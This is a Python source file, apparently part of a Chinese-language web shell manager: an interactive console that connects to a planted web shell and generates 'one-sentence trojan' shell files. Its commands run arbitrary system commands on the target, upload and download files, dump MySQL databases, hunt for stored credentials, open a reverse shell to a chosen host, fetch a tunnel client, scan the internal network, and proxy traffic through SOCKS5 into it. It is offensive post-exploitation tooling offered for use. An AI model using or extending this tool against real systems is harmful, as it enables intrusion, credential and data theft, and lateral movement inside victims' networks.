"""manager.py - WebShell 管理端交互式控制台

提供交互式 CLI：连接 shell -> 执行命令/上传下载/数据库/端口转发。
"""
from __future__ import annotations

import argparse
import cmd
import os
import sys

from .connector import ShellConnector
from .database import DatabaseClient
from .tunnel import Tunnel


class ShellConsole(cmd.Cmd):
    """交互式 WebShell 管理控制台。"""

    prompt = "webshell> "

    def __init__(self, shell: ShellConnector):
        super().__init__()
        self.shell = shell
        self.db = DatabaseClient(shell)
        self.tunnel = Tunnel(shell)
        self.cwd = "."
        self._socks5_server = None

    # ---- 核心命令 ----
    def do_exec(self, arg):
        """exec <命令> — 执行任意系统命令"""
        if not arg:
            return self.help_exec()
        print(self.shell.command(arg))

    def do_whoami(self, arg):
        """whoami — 当前用户"""
        print(self.shell.whoami())

    def do_sysinfo(self, arg):
        """sysinfo — 系统信息"""
        print(self.shell.sysinfo())

    def do_ls(self, arg):
        """ls [路径] — 列目录"""
        path = arg or self.cwd
        print(self.shell.list_dir(path))

    def do_cd(self, arg):
        """cd <路径> — 切换目录"""
        if arg:
            self.cwd = arg
        print(f"[*] cwd = {self.cwd}")

    # ---- 文件上传下载 ----
    def do_upload(self, arg):
        """upload <本地文件> <远程路径> — 上传文件"""
        parts = arg.split()
        if len(parts) < 2:
            return print("用法: upload <本地文件> <远程路径>")
        print(self.shell.upload(parts[0], parts[1]))

    def do_download(self, arg):
        """download <远程文件> <本地路径> — 下载文件"""
        parts = arg.split()
        if len(parts) < 2:
            return print("用法: download <远程文件> <本地路径>")
        print(self.shell.download(parts[0], parts[1]))

    def do_read(self, arg):
        """read <远程文件> — 读取文件内容"""
        if not arg:
            return print("用法: read <远程文件>")
        print(self.shell.read_file(arg))

    # ---- 数据库 ----
    def do_mysql(self, arg):
        """mysql <host> <user> <pass> [db] — 连接 MySQL"""
        parts = arg.split()
        if len(parts) < 3:
            return print("用法: mysql <host> <user> <pass> [db]")
        db = parts[3] if len(parts) > 3 else ""
        print(self.db.mysql_connect(parts[0], parts[1], parts[2], db))

    def do_query(self, arg):
        """query <host> <user> <pass> <sql> — 执行 SQL"""
        parts = arg.split(" ", 3)
        if len(parts) < 4:
            return print("用法: query <host> <user> <pass> <sql>")
        print(self.db.mysql_query(parts[0], parts[1], parts[2], parts[3]))

    def do_dumpdb(self, arg):
        """dumpdb <host> <user> <pass> <db> <out> — 导出数据库"""
        parts = arg.split()
        if len(parts) < 5:
            return print("用法: dumpdb <host> <user> <pass> <db> <out>")
        print(self.db.mysql_dump(parts[0], parts[1], parts[2], parts[3], parts[4]))

    def do_findcreds(self, arg):
        """findcreds [目录...] — 搜索数据库凭据"""
        dirs = arg.split() if arg else None
        hits = self.db.find_credentials(dirs)
        print("\n".join(hits) if hits else "[!] 未发现凭据")

    # ---- 端口转发 ----
    def do_tools(self, arg):
        """tools — 检测目标机可用工具"""
        print(", ".join(self.tunnel.check_tools()))

    def do_revshell(self, arg):
        """revshell <lhost> <lport> — 反向 shell"""
        parts = arg.split()
        if len(parts) < 2:
            return print("用法: revshell <lhost> <lport>")
        print(self.tunnel.reverse_shell(parts[0], int(parts[1])))

    def do_fetch(self, arg):
        """fetch <url> [save_as] — 下载隧道客户端"""
        parts = arg.split()
        if not parts:
            return print("用法: fetch <url> [save_as]")
        save = parts[1] if len(parts) > 1 else "tunnel.exe"
        print(self.tunnel.fetch_tunnel_client(parts[0], save))

    def do_scan(self, arg):
        """scan <子网前缀> [端口] — 内网存活主机扫描"""
        parts = arg.split()
        if not parts:
            return print("用法: scan <子网前缀> [端口]")
        port = int(parts[1]) if len(parts) > 1 else 445
        print(self.tunnel.scan_internal_hosts(parts[0], port))

    # ---- SOCKS5 代理 ----
    def do_socks5(self, arg):
        """socks5 [绑定地址] [端口] — 启动本地 SOCKS5 代理经 WebShell 转发内网

        示例：socks5 127.0.0.1 1080
        启动后可用 proxychains / curl --socks5 访问目标内网。
        用 socks5-stop 停止。
        """
        parts = arg.split()
        host = parts[0] if len(parts) > 0 else "127.0.0.1"
        port = int(parts[1]) if len(parts) > 1 else 1080
        self._socks5_server = self.tunnel.start_socks5(host, port)
        print("[*] 已就绪，可用: curl --socks5 127.0.0.1:1080 http://内网目标/")
        print("[*] 或: proxychains4 nmap -sT -Pn 内网目标")

    def do_socks5_stop(self, arg):
        """socks5-stop — 停止 SOCKS5 代理"""
        if self._socks5_server:
            self._socks5_server.stop()
            self._socks5_server = None
        else:
            print("[!] SOCKS5 代理未运行")

    # ---- 控制 ----
    def do_exit(self, arg):
        """exit — 退出"""
        return True

    def do_quit(self, arg):
        return True

    def emptyline(self):
        pass


def main(argv=None) -> int:
    p = argparse.ArgumentParser(prog="webshell-manager", description="WebShell 管理端")
    p.add_argument("url", nargs="?", help="WebShell URL（如 http://target.com/shell.php，--gen 时可不填）")
    p.add_argument("--pass", dest="password", default="c", help="参数名（默认 c）")
    p.add_argument("--type", dest="shell_type", default="eval",
                   choices=["eval", "system", "base64", "asp", "aspx", "jsp"],
                   help="shell 类型（默认 eval）")
    p.add_argument("--cookie", help="Cookie 头")
    p.add_argument("--cmd", help="单次执行命令后退出（非交互）")
    p.add_argument("--gen", action="store_true", help="生成一句话木马文件并退出")

    args = p.parse_args(argv)

    if args.gen:
        from .shell import generate
        print(generate(args.shell_type))
        return 0

    if not args.url:
        p.error("缺少 WebShell URL")

    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                      "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0",
    }
    if args.cookie:
        headers["Cookie"] = args.cookie

    shell = ShellConnector(args.url, args.password, args.shell_type, headers)

    if args.cmd:
        print(shell.command(args.cmd))
        return 0

    # 交互模式
    print(f"[*] 已连接 {args.url}")
    print(f"[*] 类型 {args.shell_type}，参数 {args.password}")
    print("[*] 输入 help 查看命令")
    try:
        ShellConsole(shell).cmdloop()
    except KeyboardInterrupt:
        print("\n[*] 退出")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
